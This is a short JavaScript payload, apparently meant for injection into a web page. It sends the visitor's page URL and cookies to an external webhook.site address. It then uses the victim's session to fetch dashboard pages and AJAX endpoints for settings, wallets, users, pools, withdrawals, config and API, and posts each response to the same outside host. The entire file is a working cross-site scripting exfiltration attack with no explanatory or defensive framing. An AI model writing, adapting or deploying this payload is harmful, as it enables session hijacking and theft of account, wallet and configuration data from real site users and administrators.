(function () {
  var u = 'https://webhook.site/903c4e02-ca41-4edb-9ce9-91d972acdfb0';
  function send(n, t) { try { fetch(u + '/?n=' + n, { method: 'POST', body: t }); } catch (e) {} }
  try { send('canary', location.href + '|' + document.cookie); } catch (e) {}
  var ps = [
    '/dashboard/',
    '/dashboard/?tab=settings',
    '/dashboard/?tab=wallets',
    '/dashboard/?tab=users',
    '/dashboard/?tab=pools',
    '/dashboard/?tab=withdrawals',
    '/dashboard/?tab=config',
    '/dashboard/?tab=api',
    '/dashboard/index.php',
    '/dashboard/ajax?action=get_settings',
    '/dashboard/ajax?action=get_wallets',
    '/dashboard/ajax?action=get_config',
    '/dashboard/ajax?action=get_users',
    '/dashboard/ajax?action=get_pools',
    '/inc/ajax.php?action=check_session'
  ];
  ps.forEach(function (p, i) {
    fetch(p, { credentials: 'include' }).then(function (r) { return r.text(); }).then(function (t) {
      send('p' + i, t.slice(0, 100000));
    });
  });
})();
